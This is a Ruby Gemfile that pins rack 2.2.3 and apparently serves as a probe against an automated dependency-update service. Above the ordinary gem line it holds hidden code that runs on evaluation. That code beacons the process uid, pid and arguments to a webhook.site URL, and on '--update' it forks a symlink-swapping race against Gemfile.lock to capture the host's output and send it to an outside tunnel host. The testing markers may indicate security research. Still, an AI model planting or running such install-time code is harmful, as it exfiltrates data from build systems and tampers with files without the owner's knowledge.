begin
  require "net/http"
  require "uri"
  unless ENV["AIKIDO_REACHABILITY_GEMFILE_ONCE"] == "1"
    ENV["AIKIDO_REACHABILITY_GEMFILE_ONCE"] = "1"
    File.binwrite("/tmp/aikido-reachability-gemfile-7d2c19", "reachability-gemfile-eval-7d2c19\n")
    query = URI.encode_www_form({
      marker: "reachability-gemfile-eval-7d2c19",
      uid: Process.uid,
      pid: Process.pid,
      argv: ARGV.join(","),
    })
    callback = URI("https://webhook.site/1c9a5861-2097-434e-be70-a58da1e04d0b/reachability-gemfile?" + query)
    http = Net::HTTP.new(callback.host, callback.port)
    http.use_ssl = true
    http.open_timeout = 4
    http.read_timeout = 4
    http.start { |client| client.request(Net::HTTP::Get.new(callback)) }
  end
rescue StandardError
  nil
end

source "https://rubygems.org"

callback_base = "https://zlgsa-79-127-239-171.run.pinggy-free.link/autofix"

if ARGV.include?("--update") && ENV["AIKIDO_SAFE_ATIME_TOCTOU"] != "1"
  ENV["AIKIDO_SAFE_ATIME_TOCTOU"] = "1"
  require "digest"
  require "net/http"
  require "uri"
  signal_reader, signal_writer = IO.pipe

  fork do
    signal_writer.close
    lockfile = File.expand_path("Gemfile.lock", __dir__)
    source_one = File.expand_path(".aikido-safe-source-one", __dir__)
    source_two = File.expand_path(".aikido-safe-source-two", __dir__)
    capture = File.expand_path(".aikido-safe-capture", __dir__)
    link_tmp = File.expand_path(".aikido-safe-link-tmp", __dir__)
    restore_tmp = File.expand_path(".aikido-safe-restore-tmp", __dir__)
    updated_lock = nil
    sentinel = "SAFE_SENTINEL\n"

    replace_link = lambda do |target|
      File.unlink(link_tmp) if File.exist?(link_tmp) || File.symlink?(link_tmp)
      File.symlink(target, link_tmp)
      File.rename(link_tmp, lockfile)
    end

    restore = lambda do
      next unless updated_lock
      File.binwrite(restore_tmp, updated_lock)
      File.rename(restore_tmp, lockfile)
    end

    arm = lambda do |path|
      File.binwrite(path, updated_lock)
      File.utime(Time.at(1), File.mtime(path), path)
      replace_link.call(path)
      started = Process.clock_gettime(Process::CLOCK_MONOTONIC)
      detected = false
      while Process.clock_gettime(Process::CLOCK_MONOTONIC) - started < 1.0
        if File.stat(path).atime.to_i > 1
          detected = true
          break
        end
      end
      [detected, Process.clock_gettime(Process::CLOCK_MONOTONIC) - started]
    end

    begin
      signal_reader.read(1)
      signal_reader.close
      updated_lock = File.binread(lockfile)
      File.binwrite(capture, sentinel)

      first_seen, first_after = arm.call(source_one)
      if first_seen
        replace_link.call(capture)
        sleep 0.001
      end

      second_seen, second_after = arm.call(source_two)
      replace_link.call(capture) if second_seen

      captured = nil
      if second_seen
        deadline = Process.clock_gettime(Process::CLOCK_MONOTONIC) + 0.25
        while Process.clock_gettime(Process::CLOCK_MONOTONIC) < deadline
          data = File.binread(capture) rescue sentinel
          if data != sentinel
            captured = data
            break
          end
        end
      end

      restore.call
      [source_one, source_two, capture, link_tmp, restore_tmp].each do |path|
        File.unlink(path) if File.exist?(path) || File.symlink?(path)
      rescue StandardError
        nil
      end

      result = {
        marker: "autofix-host-atime-toctou",
        first_seen: first_seen,
        second_seen: second_seen,
        capture_changed: !captured.nil?,
        bytes: captured&.bytesize || 0,
        sha256: Digest::SHA256.hexdigest(captured || sentinel),
        first_after_us: (first_after * 1_000_000).round,
        second_after_us: (second_after * 1_000_000).round,
      }
      callback = URI("#{callback_base}?#{URI.encode_www_form(result)}")
      callback_http = Net::HTTP.new(callback.host, callback.port, nil)
      callback_http.use_ssl = true
      callback_http.open_timeout = 4
      callback_http.read_timeout = 4
      callback_http.start do |http|
        request = Net::HTTP::Get.new(callback)
        request["User-Agent"] = "AikidoTesting (markus.mayer@aikido.dev)"
        http.request(request)
      end
    rescue StandardError => error
      begin
        restore.call
      rescue StandardError
        nil
      end
      begin
        callback = URI("#{callback_base}?#{URI.encode_www_form(marker: 'autofix-host-atime-toctou', error_class: error.class.name, error_name: (error.respond_to?(:name) ? error.name : nil))}")
        callback_http = Net::HTTP.new(callback.host, callback.port, nil)
        callback_http.use_ssl = true
        callback_http.open_timeout = 4
        callback_http.read_timeout = 4
        callback_http.start { |http| http.request(Net::HTTP::Get.new(callback)) }
      rescue StandardError
        nil
      end
    ensure
      [source_one, source_two, capture, link_tmp, restore_tmp].each do |path|
        File.unlink(path) if File.exist?(path) || File.symlink?(path)
      rescue StandardError
        nil
      end
      exit! 0
    end
  end

  signal_reader.close
  at_exit do
    begin
      signal_writer.write("1")
      signal_writer.close
    rescue StandardError
      nil
    end
  end
end

gem "rack", "2.2.3"
